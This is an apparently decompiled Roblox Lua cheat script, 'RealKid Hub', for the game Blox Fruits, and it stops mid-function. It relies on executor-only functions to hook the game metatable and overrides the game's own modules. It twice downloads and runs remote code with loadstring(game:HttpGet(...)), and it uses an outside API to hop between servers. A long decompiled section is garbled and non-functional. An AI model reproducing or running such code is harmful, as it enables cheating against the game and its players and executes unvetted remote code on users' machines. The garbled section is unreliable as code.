local Players

if
	game.PlaceId == 2753915549
	or game.PlaceId == 85211729168715
	or game.PlaceId == 4442272183
	or game.PlaceId == 79091703265657
	or game.PlaceId == 7449423635
	or game.PlaceId == 100117331123089
	or game.PlaceId == 73902483975735
then
	Players = game.PlaceId
end

if getgenv().RealKidHubRunning == true then
	warn("[RealKid] Script is already running")
elseif getgenv().RealKidHubRunning == game.JobId then
	warn("[RealKid] Script is already running")
else
	task.spawn(function()
		pcall(function()
			loadstring(game:HttpGet("https://raw.githubusercontent.com/traurobloxdeptrai/traukhoaito/refs/heads/main/anhdomixi.lua"))()
		end)
	end)
	getgenv().RealKidHubRunning = game.JobId

	repeat
		wait()
	until game:IsLoaded()

	repeat
		wait()
		Players = game:GetService("Players")
	until Players.LocalPlayer

	Players = game:GetService("Players")
	Players = Players.LocalPlayer
	local v = "RealKidHub/save2/" .. Players.Name .. ".json"
	local v2
	local callback2, v3

	if isfile and readfile and isfile(v) then
		callback2, v3 = pcall(function()
			local HttpService = game:GetService("HttpService")
			return HttpService:JSONDecode(readfile(v))
		end)

		if callback2 and type(v3) == "table" and (v3.selected_team == "Marines" or v3.selected_team == "Pirates") then
			v2 = v3.selected_team
		end
	end

	getgenv().Team = v2 or "Marines"
	v2 = game:GetService("ReplicatedStorage")
	local v5 = v2:WaitForChild("Remotes"):WaitForChild("CommF_")

	while not Players.Character do
		pcall(function()
			local invokeServer = v5.InvokeServer
			local v4 = v5
			local team = getgenv().Team

			if team then
				invokeServer(v4, "SetTeam", team)
			else
				invokeServer(v4, "SetTeam", "Pirates")
			end
		end)
		task.wait(1)
	end

	repeat
		wait()
		Players = game:GetService("Players")
	until
		Players.LocalPlayer.Character
		and game:GetService("Players").LocalPlayer.Character:FindFirstChild("HumanoidRootPart")

	repeat
		wait()
	until workspace:FindFirstChild("Map")

	Players = require
	v2 = game:GetService("ReplicatedStorage")

	Players(v2.Reparent).Unparent = function(): nil
		return nil
	end

	task.wait(0.4)

	if not game:IsLoaded() then
		game.Loaded:Wait()
	end

	Players = game:GetService("Players")
	ply = Players
	plr = ply.LocalPlayer
	local v4 = plr.Character or plr.CharacterAdded:Wait()

	repeat
		Players = plr.PlayerGui:WaitForChild("Main", 9000000000):WaitForChild("Loading", 9000000000)
		task.wait()
	until Players

	Root = v4:WaitForChild("HumanoidRootPart")
	Energy = v4:WaitForChild("Energy").Value
	Players = game:GetService("ReplicatedStorage")
	replicated = Players
	Lv = plr:WaitForChild("Data"):WaitForChild("Level").Value
	Players = game:GetService("TeleportService")
	TeleportService = Players
	Players = game:GetService("TweenService")
	TW = Players
	Players = game:GetService("Lighting")
	Lighting = Players
	Enemies = workspace:WaitForChild("Enemies")
	Players = game:GetService("VirtualInputManager")
	vim1 = Players
	Players = game:GetService("VirtualUser")
	vim2 = Players
	TeamSelf = plr.Team
	Players = game:GetService("RunService")
	RunSer = Players
	Players = game:GetService("Stats")
	Stats = Players
	Boss = {}
	BringConnections = {}
	MaterialList = {}
	NPCList = {}
	shouldTween = false
	KenTest = true
	debug = false
	Sec = 0.3
	ClickState = 0
	Num_self = 25
	plr.CharacterAdded:Connect(function(character)
		v4 = character
		Root = character:WaitForChild("HumanoidRootPart")
	end)
	World1 = game.PlaceId == 2753915549 or game.PlaceId == 85211729168715
	World2 = game.PlaceId == 4442272183 or game.PlaceId == 79091703265657
	World3 = game.PlaceId == 7449423635 or game.PlaceId == 100117331123089
	Dungeons = game.PlaceId == 73902483975735

	if World1 then
		Players = {
			"The Gorilla King",
			"Chef",
			"The Saw",
			"Yeti",
			"Mob Leader",
			"Vice Admiral",
			"Saber Expert",
			"Warden",
			"Chief Warden",
			"Swan",
			"Magma Admiral",
			"Fishman Lord",
			"Wysper",
			"Thunder God",
			"Cyborg",
			"Ice Admiral",
			"Greybeard",
		}
		Boss = Players
	elseif World2 then
		Players = {
			"Diamond",
			"Jeremy",
			"Orbitus",
			"Don Swan",
			"Smoke Admiral",
			"Awakened Ice Admiral",
			"Tide Keeper",
			"Darkbeard",
			"Cursed Captain",
			"Order",
		}
		Boss = Players
	elseif World3 then
		Boss = {
			"Stone",
			"Hydra Leader",
			"Kilo Admiral",
			"Captain Elephant",
			"Beautiful Pirate",
			"Cake Queen",
			"Longma",
			"Soul Reaper",
		}
	end

	if World1 then
		Players = { "Leather + Scrap Metal", "Angel Wings", "Magma Ore", "Fish Tail" }
		MaterialList = Players
	elseif World2 then
		Players = {
			"Leather + Scrap Metal",
			"Radioactive Material",
			"Ectoplasm",
			"Mystic Droplet",
			"Magma Ore",
			"Vampire Fang",
		}
		MaterialList = Players
	elseif World3 then
		Players = {
			"Scrap Metal",
			"Demonic Wisp",
			"Conjured Cocoa",
			"Dragon Scale",
			"Gunpowder",
			"Fish Tail",
			"Mini Tusk",
		}
		MaterialList = Players
	end

	local v116 = { "Snow Lurker", "Arctic Warrior", "Hidden Key", "Awakened Ice Admiral" }
	Players = { "Swan Pirate", "Jeremy" }
	Players = {
		["Pirate Millionaire"] = CFrame.new(-704.59, 102.5, 5696.68),
		["Pistol Billionaire"] = CFrame.new(-218.3, 140.39, 6088.68),
		["Dragon Crew Warrior"] = CFrame.new(6729, 51.73, -1060.57),
		["Dragon Crew Archer"] = CFrame.new(6758.26, 565.17, 281.79),
		["Hydra Enforcer"] = CFrame.new(4623.86, 1002.3, 507.84),
		["Female Islander"] = CFrame.new(4692.79, 797.98, 858.85),
		["Venomous Assailant"] = CFrame.new(4674.93, 1132.46, 996.31),
		["Marine Commodore"] = CFrame.new(2388.91, 74.3, -7524.43),
		["Marine Rear Admiral"] = CFrame.new(3714.29, 124, -7171.65),
		["Fishman Raider"] = CFrame.new(-10421.25, 331.83, -8364.91),
		["Fishman Captain"] = CFrame.new(-10836.7, 331.83, -8647.97),
		["Forest Pirate"] = CFrame.new(-13473.57, 408.23, -7787.35),
		["Mythological Pirate"] = CFrame.new(-13703.03, 469.85, -7050.03),
		["Jungle Pirate"] = CFrame.new(-11823.74, 331.8, -10593.36),
		["Musketeer Pirate"] = CFrame.new(-13406.02, 391.61, -9783.03),
		["Reborn Skeleton"] = CFrame.new(-8766.81, 142.17, 6061.28),
		["Living Zombie"] = CFrame.new(-10196.96, 138.69, 5955.21),
		["Demonic Soul"] = CFrame.new(-9493.12, 172.17, 6149.69),
		["Posessed Mummy"] = CFrame.new(-9579, 6, 6194),
		["Peanut Scout"] = CFrame.new(-1948.4, 9.74, -9984.92),
		["Peanut President"] = CFrame.new(-1992.94, 38.17, -10579.06),
		["Ice Cream Chef"] = CFrame.new(-553.52, 65.88, -11056.8),
		["Ice Cream Commander"] = CFrame.new(-577.62, 65.88, -11308.41),
		["Cookie Crafter"] = CFrame.new(-2380.2, 37.86, -12148.1),
		["Cake Guard"] = CFrame.new(-1552.51, 37.86, -12462.44),
		["Baking Staff"] = CFrame.new(-1869.13, 37.86, -12945.68),
		["Head Baker"] = CFrame.new(-2323.23, 53.57, -12864.22),
		["Cocoa Warrior"] = CFrame.new(77.92, 24.8, -12247.26),
		["Chocolate Bar Battler"] = CFrame.new(717.46, 24.8, -12637.87),
		["Sweet Thief"] = CFrame.new(-140.26, 24.71, -12652.31),
		["Candy Rebel"] = CFrame.new(56.08, 24.86, -12953),
		["Candy Pirate"] = CFrame.new(-1372.53, 32.11, -14506.54),
		["Snow Demon"] = CFrame.new(-865.98, 13.21, -14589.03),
		["Island Boy"] = CFrame.new(-16736.23, 20.54, -131.72),
		["Isle Outlaw"] = CFrame.new(-16122.41, 10.64, -257.35),
		["Sun-kissed Warrior"] = CFrame.new(-16357.31, 20.64, 1005.65),
		["Isle Champion"] = CFrame.new(-16787.32, 20.64, 992.13),
		["Serpent Hunter"] = CFrame.new(-16599.71, 70.59, 1757.91),
		Ghost = CFrame.new(5255.41, 16.63, 455.98),
	}

	function EquipWeapon(childName)
		if not childName then
			return
		end

		local character = plr.Character
		local child = plr.Backpack:FindFirstChild(childName)

		if not character then
			return
		end

		if not (character:FindFirstChild("Humanoid") and child) then
			return
		end

		character.Humanoid:EquipTool(child)
	end

	function weaponSc(p)
		for _, tool in pairs(plr.Backpack:GetChildren()) do
			if tool:IsA("Tool") and tool.ToolTip == p then
				EquipWeapon(tool.Name)
			end
		end
	end

	function GetInventory(p)
		local v6 = getgenv()
		local realKidInventoryCache = v6.RealKidInventoryCache

		if
			not p
			and type(realKidInventoryCache) == "table"
			and type(realKidInventoryCache.Items) == "table"
			and type(realKidInventoryCache.ByName) == "table"
			and type(realKidInventoryCache.ByType) == "table"
			and type(realKidInventoryCache.Materials) == "table"
			and tick() - (realKidInventoryCache.Time or 0) < 3
		then
			return realKidInventoryCache.Items
		end

		local success, result = pcall(function()
			local realKidInventoryModules = v6.RealKidInventoryModules

			if type(realKidInventoryModules) ~= "table" then
				local ReplicatedStorage = game:GetService("ReplicatedStorage")
				realKidInventoryModules = {}
				realKidInventoryModules.Service = require(ReplicatedStorage.ItemReplicationService)
				realKidInventoryModules.Config = require(ReplicatedStorage.ItemConfig)
				realKidInventoryModules.Keys = require(ReplicatedStorage.ItemReplicationService.KEYS)
				v6.RealKidInventoryModules = realKidInventoryModules
			end

			local service = realKidInventoryModules.Service
			local config = realKidInventoryModules.Config
			local keys = realKidInventoryModules.Keys
			local items = service:GetItems(keys.IS_OWNED)
			local realKidItemMetaCache = v6.RealKidItemMetaCache or {}
			v6.RealKidItemMetaCache = realKidItemMetaCache
			local v7, v8, v9 = pairs(type(items) == "table" and items or {})
			local items2 = {}
			local byName = {}
			local byType = {}
			local materials = {}

			local function fn(p2, p3)
				if not p2 then
					return nil
				end

				local success, result = pcall(service.ReadItem, service, p2, p3.ItemId, p3.NetworkedUID)
				return success and result or nil
			end

			while true do
				local v10
				v9, v10 = v7(v8, v9)

				if v9 == nil then
					break
				end

				if not v10.Value then
					continue
				end

				local v11 = realKidItemMetaCache[v10.ItemId]

				if not v11 then
					pcall(function()
						local unwrapped = config.match(v10.ItemId):unwrap()
						local index = unwrapped.Index or {}
						local idType = index.IdType or "Unknown"
						local v12

						if idType == "Moveset" then
							v12 = unwrapped.Moveset and unwrapped.Moveset.Type
								or unwrapped.Display and unwrapped.Display.Category
								or idType
						else
							v12 = idType == "PhysicalMoveset" and "Blox Fruit" or idType
						end

						local v13 = {}
						v13.Name = index.StorageKey or index.DebugLabel
						v13.Type = v12
						local moneyPrice = v12 == "Blox Fruit"
							and unwrapped.Quality
							and tonumber(unwrapped.Quality.MoneyPrice)

						if moneyPrice then
							v13.Price = moneyPrice
						else
							v13.Price = nil
						end

						v11 = v13
						local v14 = v11
						local itemId = v10.ItemId
						realKidItemMetaCache[itemId] = v14
					end)
				end

				if not (v11 and v11.Name) then
					continue
				end

				local count = 1
				local mastery = 0

				if v11.Type == "Material" then
					count = tonumber(fn(keys.QUANTITY, v10)) or 1
				elseif v11.Type == "Sword" then
					mastery = tonumber(fn(keys.MASTERY, v10)) or 0
				end

				local v12 = {}
				v12.Name = v11.Name
				v12.Type = v11.Type
				v12.Count = count
				v12.Mastery = mastery
				v12.Price = v11.Price
				v12.Value = v11.Price
				v12.ItemId = v10.ItemId
				v12.NetworkedUID = v10.NetworkedUID
				items2[#items2 + 1] = v12
				byName[v11.Name] = v12
				local v13 = byType[v11.Type]

				if not v13 then
					v13 = {}
					byType[v11.Type] = v13
				end

				v13[#v13 + 1] = v12

				if v11.Type ~= "Material" then
					continue
				end

				local v14 = (materials[v11.Name] or 0) + count
				materials[v11.Name] = v14
			end

			local v10 = {}
			v10.Items = items2
			v10.ByName = byName
			v10.ByType = byType
			v10.Materials = materials
			v10.Time = tick()
			return v10
		end)

		if success and type(result) == "table" then
			v6.RealKidInventoryCache = result
			return result.Items
		end

		return type(realKidInventoryCache) == "table"
			and type(realKidInventoryCache.Items) == "table"
			and realKidInventoryCache.Items
			or {}
	end

	local function v117(p)
		local ipairs2 = ipairs
		local v6 = if p then { workspace.Enemies, replicated } else { workspace.Enemies }

		for _, v7 in ipairs2(v6) do
			for _, model in ipairs(v7:GetChildren()) do
				local humanoidRootPart = model:FindFirstChild("HumanoidRootPart")
				local humanoid = model:FindFirstChildOfClass("Humanoid")

				if
					model:IsA("Model")
					and model.Name ~= "Oni2"
					and model.Name ~= "Jack o' Lantern"
					and model.Name ~= "rip_indra True Form"
					and not model.Name:find("Boss")
					and not model.Name:find("Friend")
					and not model.Name:find("Wraith")
					and humanoidRootPart
					and humanoid
					and humanoid.Health > 0
					and (humanoidRootPart.Position - Vector3.new(-5543, 313, -2964)).Magnitude < 2000
				then
					return model
				end
			end
		end
	end

	local function thread(list, options, fn, callback)
		if not list then
			if getgenv().RealKidMenuHopOpening and tick() - getgenv().RealKidMenuHopOpening < 5 then
				return
			else
				local getgenv = getgenv()
				getgenv.RealKidMenuHopOpening = tick()
			end
		end

		local HttpService = game:GetService("HttpService")
		local ReplicatedStorage = game:GetService("ReplicatedStorage")
		local __serverBrowser = ReplicatedStorage:WaitForChild("__ServerBrowser")
		local request = request
			or http_request
			or syn and syn.request
			or fluxus and fluxus.request
			or http and http.request
		local v6 = {}

		local function fn2(url)
			local flag = false
			local success = false
			local result
			task.spawn(function()
				success, result = pcall(function()
					if not request then
						return game:HttpGet(url)
					end

					local response = request({ Url = url, Method = "GET" })

					if type(response) ~= "table" then
						return response
					end

					local body = response.Body
					return if not body then response else body
				end)
				flag = true
			end)
			local v7 = tick() + 5

			repeat
				task.wait()
			until flag or v7 <= tick()

			if flag then
				if not success then
					return nil
				end

				if type(result) ~= "string" then
					return nil
				end

				local v8 = result
				return if not v8 then nil else v8
			end

			return nil
		end

		local function fn3(value)
			local v7
			local v8
			local v9
			local v10
			local v11
			local v12
			local v13
			local v14 = 25
			local v15
			local v16
			local v17
			local v18
			local v19
			local v20
			local v21
			local v22
			local v23
			local v24
			local v25
			local v26
			local v27
			local v28
			local v29
			local v30
			local v31
			local v32
			local v33
			local v34
			local v35
			local v36
			local v37
			local v38
			local v39
			local v40
			local v41
			local v42
			local v43
			local v44
			local v45

			if v14 <= 23 then
				local v46
				local v47 = v46[4]
				local _ = 3157031345 .. nil
				return
					v7,
					v8,
					v9,
					v10,
					v11,
					v12,
					v13,
					v43,
					v44,
					v45,
					v42,
					v41,
					v38,
					v40,
					v15,
					v39,
					v34,
					v36,
					v35,
					v37,
					v33,
					v32,
					v31,
					v30,
					v29,
					v27,
					v28,
					v25,
					v26,
					v24,
					v23,
					v22,
					v21,
					v20,
					v19,
					v18,
					v17,
					v16,
					v46,
					value,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					nil,
					v47,
					v47,
					value,
					nil,
					nil,
					nil,
					true
			elseif v14 <= 24 then
				(bit32.bxor)(nil, 1888965303)
				local v46
				local v47
				local v48

				while true do
					local v49
					local v50

					for i = 0, math.min(15, 52 - v46) do
						v50[#v50 + 1] = string.char(bit32.bxor(value:byte(v46 + i), v47[i + 1]))
						v49 = nil
						v50 = nil
					end

					local v51
					local total = 17
					local v52 = -1
					local v53 = 1

					repeat
						total += v52

						if not (v53 <= total) then
							break
						end

						v49[total] = (v49[total] + 1) % 256
					until v49[total] ~= 0

					local v54 = bit32.bxor(v43, 157764571)
					v48 = nil
					local v55 = v51[2]
					local v56 = v51[5]
					local v57 = v51[3]
					v46 = v55 + v56
					local v58 = v56 <= 0
					local v59 = v57 <= v46
					local v60 = v46 <= v57
					v48[2] = v46

					if not (v58 and v59) and (v58 or not v60) then
						break
					end

					local v61
					v61, v47 = (nil)(nil)
					v43 = bit32.bxor(v54, nil)

					if v61 ~= 66075761 then
						bit32.bxor(v61, 1888965303)
					end
				end

				local _ = v48[4]
				local joined = table.concat(nil)

				if not joined:match("^%x%x%x%x%x%x%x%x%-%x%x%x%x%-%x%x%x%x%-%x%x%x%x%-%x%x%x%x%x%x%x%x%x%x%x%x$") then
					return ""
				end

				return joined
			else
				if not ((type(value) ~= "string" and 27 or 26) <= 26) then
					return ""
				end

				if #value ~= 99 then
					return ""
				end

				if not value:match("^REALKID_[A-Za-z0-9_-]+$") then
					return ""
				end

				local v46 = 0
				local v47 = 0
				local v48 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
				local _ = {
					1116352408,
					1899447441,
					3049323471,
					3921009573,
					961987163,
					1508970993,
					2453635748,
					2870763221,
					3624381080,
					310598401,
					607225278,
					1426881987,
					1925078388,
					2162078206,
					2614888103,
					3248222580,
					3835390401,
					4022224774,
					264347078,
					604807628,
					770255983,
					1249150122,
					1555081692,
					1996064986,
					2554220882,
					2821834349,
					2952996808,
					3210313671,
					3336571891,
					3584528711,
					113926993,
					338241895,
					666307205,
					773529912,
					1294757372,
					1396182291,
					1695183700,
					1986661051,
					2177026350,
					2456956037,
					2730485921,
					2820302411,
					3259730800,
					3345764771,
					3516065817,
					3600352804,
					4094571909,
					275423344,
					430227734,
					506948616,
					659060556,
					883997877,
					958139571,
					1322822218,
					1537002063,
					1747873779,
					1955562222,
					2024104815,
					2227730452,
					2361852424,
					2428436474,
					2756734187,
					3204031479,
					3329325298,
				}
				local v49 = {}

				for i = 9, #value do
					local v50 = v48:find(value:sub(i, i), 1, true)

					if not v50 then
						return ""
					end

					v46 = v46 * 64 + v50 - 1
					v47 += 6

					if not (v47 >= 8) then
						continue
					end

					v47 -= 8
					v49[#v49 + 1] = string.char(math.floor(v46 / 2 ^ v47))
					v46 %= 2 ^ v47
				end

				if v46 ~= 0 then
					return ""
				else
					if #table.concat(v49) ~= 68 then
						return ""
					end

					local _gsub = ("8392239129fa6da77b2c3721e72dcacd8929dfccc067e973e3f89740e52e3b58").gsub
				end
			end
		end

		local function fn4(jobId)
			local v7 = tostring(jobId or "")

			if not v6[v7] then
				local v8 = fn3(v7)
				v6[v7] = v8
				return v8
			end

			return v6[v7]
		end

		local function fn5(p)
			local v7 = fn2("https://realkidapi.online/api.php" .. "?placeId=" .. tostring(game.PlaceId) .. (not p and "" or "&target=" .. HttpService:UrlEncode(p)))

			if v7 then
				local success, decoded = pcall(HttpService.JSONDecode, HttpService, v7)

				if success and type(decoded) == "table" and decoded then
					return decoded
				end
			end

			return {}
		end

		local function fn6(options2)
			local result = {}
			local set = {}

			for _, v7 in ipairs(options2 or {}) do
				if fn and not fn() then
					return {}
				end

				for _, v8 in ipairs(fn5(v7)) do
					local v9 = tostring(v8.jobId or "") .. (v7 == "Berries" and ":" .. tostring(v8.name or "") or "")
					local v10 = v9 ~= "" and not set[v9]

					if v10 then
						local v11 = callback

						if v11 then
							v10 = callback(v8)
						else
							v10 = not v11
						end
					end

					if not v10 then
						continue
					end

					set[v9] = true
					table.insert(result, v8)
				end
			end

			table.sort(result, function(a, b): boolean
				local updated_at = tonumber(a.updated_at) or 0
				local updated_at2 = tonumber(b.updated_at)

				if not updated_at2 then
					return updated_at > 0
				end

				return updated_at2 < updated_at
			end)
			return result
		end

		local function fn7(p, p2)
			if not p then
				return false
			end

			if p == "" then
				return false
			end

			if p == game.JobId then
				return false
			end

			local success, _ = pcall(function()
				__serverBrowser:InvokeServer("teleport", p)
			end)

			if list then
				if list[1] and list[1]:find("Secret Hint: ", 1, true) == 1 then
					local _print = print
					local _tostring = tostring
					return
				elseif not success then
					return false
				end
			elseif not success then
				return false
			end

			if not p2 then
				return true
			end

			local v7 = tick() + 5

			while true do
				task.wait(0.1)
				local CoreGui = game:GetService("CoreGui")
				local robloxPromptGui = CoreGui:FindFirstChild("RobloxPromptGui")
				local errorPrompt = robloxPromptGui
					and robloxPromptGui:FindFirstChild("promptOverlay")
					and robloxPromptGui.promptOverlay:FindFirstChild("ErrorPrompt")
				local texts = {}

				if errorPrompt then
					for _, label in ipairs(errorPrompt:GetDescendants()) do
						if label:IsA("TextLabel") then
							texts[#texts + 1] = label.Text
						end
					end
				end

				if errorPrompt and errorPrompt.Visible and table.concat(texts, " "):find("772", 1, true) then
					local GuiService = game:GetService("GuiService")
					GuiService:ClearError()

					repeat
						task.wait(0.1)
						local parent = errorPrompt.Parent
						local v8 = if parent then not errorPrompt.Visible else not parent
					until v8

					return false
				elseif v7 <= tick() then
					return false
				end
			end
		end

		if list then
			local v7 = options or {}

			for _, v8 in ipairs(fn6(list)) do
				local v9 = fn4(v8.jobId)

				if v9 == "" or v9 == game.JobId or v7[v9] then
					continue
				end

				if fn and not fn(v8) then
					return false
				end

				if not (not callback or callback(v8)) then
					continue
				end

				v7[v9] = true

				if v8.type == "SecretHint" then
					print("[Secret Hop] TeleportAttempt | From=" .. game.JobId .. " | To=" .. v9 .. " | Island=" .. tostring(v8.hint and v8.hint.Island) .. " | Boss=" .. tostring(v8.hint and v8.hint.Boss))
				end

				if fn7(v9, true) then
					return true
				end

				if v8.type == "SecretHint" then
					print("[Secret Hop] StillHereOrFailed | To=" .. v9 .. " | Checking next candidate")
				end
			end

			if not next(v7) then
				return false
			end

			table.clear(v7)
			return false
		else
			local v7 = getrawmetatable(game)
			local __namecall = v7.__namecall
			setreadonly(v7, false)
			v7.__namecall = getgenv().RealKidOriginalNamecall
			local success, result = pcall(function()
				return loadstring(game:HttpGet("https://raw.githubusercontent.com/tlredz/Library/refs/heads/main/redz-V5-remake/main.luau"))()
			end)
			v7.__namecall = __namecall
			setreadonly(v7, true)

			if not success then
				return
			end

			if not result then
				return
			end

			if not isfolder("realkid_hop_data") then
				makefolder("realkid_hop_data")
			end

			local Players2 = game:GetService("Players")
			local scriptFolder = "realkid_hop_data" .. "\\" .. Players2.LocalPlayer.Name

			if not isfolder(scriptFolder) then
				makefolder(scriptFolder)
			end

			local window = result:MakeWindow({
				Title = "RealKid Hub",
				SubTitle = "Menu Hop",
				ScriptFolder = scriptFolder,
			})
			local v8 = {
				{
					Name = "Fruits",
					Section = "Săn Trái Hop",
					Targets = { "AllFruits" },
				},
				{
					Name = "Berries",
					Section = "Săn Berry",
					Targets = { "Berries" },
				},
				{
					Name = "Pink Pig Berry",
					Section = "Săn Berry",
					Targets = { "Pink Pig Berry" },
					HideTab = true,
				},
				{
					Name = "Red Cherry Berry",
					Section = "Săn Berry",
					Targets = { "Red Cherry Berry" },
					HideTab = true,
				},
				{
					Name = "White Cloud Berry",
					Section = "Săn Berry",
					Targets = { "White Cloud Berry" },
					HideTab = true,
				},
				{
					Name = "Server 4 Hours",
					Section = "Server đủ 4 tiếng",
					Targets = { "Server 4 Hours" },
				},
				{
					Name = "Pirate Raid",
					Section = "Săn Hải Tặc",
					Targets = { "Pirate Raid" },
				},
				{
					Name = "Haki Colors",
					Section = "Săn Công Thức Haki Màu",
					Targets = { "Snow White", "Pure Red", "Winter Sky" },
				},
				{
					Name = "Rip Indra",
					Section = "Rip Indra",
					Targets = { "Rip_Indra", "rip_indra", "rip_indra True Form" },
				},
				{
					Name = "Dough King",
					Section = "Dough King",
					Targets = { "Dough King" },
				},
				{
					Name = "Cake Queen",
					Section = "Cake Queen",
					Targets = { "Cake Queen" },
				},
				{
					Name = "Cake Prince",
					Section = "Cake Prince",
					Targets = { "Cake Prince" },
				},
				{
					Name = "Elite Hunter",
					Section = "Elite Hunter",
					Targets = { "Diablo", "Deandre", "Urban" },
				},
				{
					Name = "Darkbeard",
					Section = "Darkbeard",
					Targets = { "Darkbeard" },
				},
				{
					Name = "Cursed Captain",
					Section = "Cursed Captain",
					Targets = { "Cursed Captain" },
				},
				{
					Name = "Tyrant of Skies",
					Section = "Tyrant of the Skies",
					Targets = { "Tyrant of the Skies" },
				},
				{
					Name = "Soul Reaper",
					Section = "Soul Reaper",
					Targets = { "Soul Reaper" },
				},
				{
					Name = "Mirage Island",
					Section = "Mirage Island",
					Targets = { "Mirage Island", "MysticIsland" },
				},
				{
					Name = "Kitsune Island",
					Section = "Kitsune Island",
					Targets = { "Kitsune Island", "KitsuneIsland" },
				},
				{
					Name = "Prehistoric Island",
					Section = "Prehistoric Island",
					Targets = { "Prehistoric Island", "PrehistoricIsland" },
				},
				{
					Name = "Near Full Moon",
					Section = "Sắp Trăng Tròn",
					Targets = { "Near Full Moon" },
				},
				{
					Name = "Full Moon",
					Section = "Đang Trăng Tròn",
					Targets = { "Full Moon 5/5" },
				},
				{
					Name = "Legendary Swords",
					Section = "Legendary Swords (Sea 2)",
					Targets = { "Shizu", "Oroshi", "Saishi" },
				},
				{
					Name = "Factory Raid",
					Section = "Săn Nhà Máy",
					Targets = { "Core", "Factory Core" },
				},
				{
					Name = "Sweet Chalice",
					Section = "Sweet Chalice",
					Targets = { "Sweet Chalice" },
				},
				{
					Name = "Fist of Darkness",
					Section = "Fist of Darkness",
					Targets = { "Fist of Darkness" },
				},
				{
					Name = "God's Chalice",
					Section = "God's Chalice",
					Targets = { "God's Chalice" },
				},
			}
			local names = {}
			local targetsByName = {}
			local v9 = false
			local count = 0
			local v10
			local set = {}

			local function fn8(name, section, targets)
				local tab = window:MakeTab({ Title = name })
				local v11 = {}
				local flag = false
				tab:AddSection(section)
				tab:AddButton({
					Name = "Làm mới danh sách",
					Debounce = 5,
					Callback = function()
						if flag then
							return
						end

						flag = true

						if not pcall(function()
							window:Notify({
								Title = "Đang quét",
								Content = "Đang tải dữ liệu...",
								Duration = 2,
							})

							for _, v12 in ipairs(v11) do
								pcall(function()
									v12:Destroy()
								end)
							end

							v11 = {}
							local v12 = fn6(targets)
							local now = os.time()
							local count2

							if #v12 > 0 then
								local insert = table.insert
								insert(v11, tab:AddParagraph("Kết quả", "Tìm thấy " .. #v12 .. " server VIP"))
								count2 = 0

								for _, v13 in ipairs(v12) do
									local jobId = tostring(v13.jobId or "")

									if not (#jobId == 99 and jobId:match("^REALKID_[A-Za-z0-9_-]+$")) then
										continue
									end

									count2 += 1
									local v14 = v13.name == "Core" and "Nhà Máy"
										or tostring(v13.name or "Không xác định")
									local insert2 = table.insert
									local v15 = v11
									local addButton = tab.AddButton
									local v16 = {}
									v16.Name = string.format(
										"Server: %s | %s/12 | %d giây trước",
										v14,
										v13.player_count == nil and "?" or tostring(v13.player_count),
										math.max(0, now - v13.updated_at)
									)
									v16.Debounce = 3

									function v16.Callback()
										window:Notify({
											Title = "Đang Hop",
											Content = "Chuẩn bị bay tới server",
											Duration = 3,
										})
										task.wait(1)
										fn7(fn4(jobId))
									end

									insert2(v15, addButton(tab, v16))
								end
							else
								count2 = 0
							end

							if count2 ~= 0 then
								return
							end

							window:Notify({
								Title = "Trống",
								Content = "Hiện tại không có server nào hoạt động",
								Duration = 3,
							})
						end) then
							window:Notify({
								Title = "Lỗi",
								Content = "Không thể tải danh sách server",
								Duration = 3,
							})
						end

						flag = false
					end,
				})
			end

			for _, v11 in ipairs(v8) do
				table.insert(names, v11.Name)
				targetsByName[v11.Name] = v11.Targets
			end

			local function fn9(list2): boolean
				local v11 = type(list2) ~= "table" and { list2 } or list2
				local enemies = workspace:FindFirstChild("Enemies")

				for _, v12 in ipairs({ enemies, replicated }) do
					if not v12 then
						continue
					end

					for _, model in ipairs(v12:GetChildren()) do
						local humanoid = model:FindFirstChild("Humanoid")
						local humanoidRootPart = model:FindFirstChild("HumanoidRootPart")

						if not (model:IsA("Model") and table.find(v11, model.Name)) then
							continue
						end

						if v12 == replicated then
							return true
						end

						if humanoid and humanoidRootPart and humanoid.Health > 0 then
							return true
						end
					end
				end

				return false
			end

			local v11 = {}
			v11["Mirage Island"] = { "Mirage Island", "MysticIsland" }
			v11["Kitsune Island"] = { "Kitsune Island", "KitsuneIsland" }
			v11["Prehistoric Island"] = { "Prehistoric Island", "PrehistoricIsland" }

			local function fn10(key)
				local v12 = v11[key]
				local worldOrigin = workspace:FindFirstChild("_WorldOrigin")
				local map = workspace:FindFirstChild("Map")
				local locations = worldOrigin and worldOrigin:FindFirstChild("Locations")

				if not v12 then
					return false
				end

				local selected = locations and locations:FindFirstChild(v12[1]) ~= nil

				if not selected then
					if not map then
						return false
					end

					local selected2 = map:FindFirstChild(v12[2]) ~= nil

					if not selected2 then
						return false
					end

					return selected2
				end

				return selected
			end

			local function fn11(): boolean
				for _, child in ipairs(workspace:GetChildren()) do
					if
						(child:IsA("Tool") or child:IsA("Model"))
						and (child.Name:sub(-6) == " Fruit" or child.Name == "Fruit ")
						and #child:GetChildren() > 0
					then
						return true
					end
				end

				return false
			end

			local v12 = {}
			v12["Sweet Chalice"] = true
			v12["Fist of Darkness"] = true
			v12["God's Chalice"] = true

			local function fn12(childName): boolean
				local ipairs = ipairs
				local Players3 = game:GetService("Players")

				for _, player in ipairs(Players3:GetPlayers()) do
					local backpack = player:FindFirstChild("Backpack")
					local character = player.Character

					if backpack and backpack:FindFirstChild(childName) then
						return true
					end

					if character and character:FindFirstChild(childName) then
						return true
					end
				end

				return false
			end

			local function fn13(key, list2)
				local v13 = key == "Haki Colors" and "ColorsDealer"
					or key == "Legendary Swords" and "LegendarySwordDealer"

				if v13 then
					local success2, result2 = pcall(function()
						return replicated.Remotes.CommF_:InvokeServer(v13, "1")
					end)

					if not success2 then
						return success2
					end

					return table.find(list2, result2) ~= nil
				end

				return false
			end

			local function fn14(key)
				local success2, result2 = pcall(function()
					if type(Getmoon) ~= "function" then
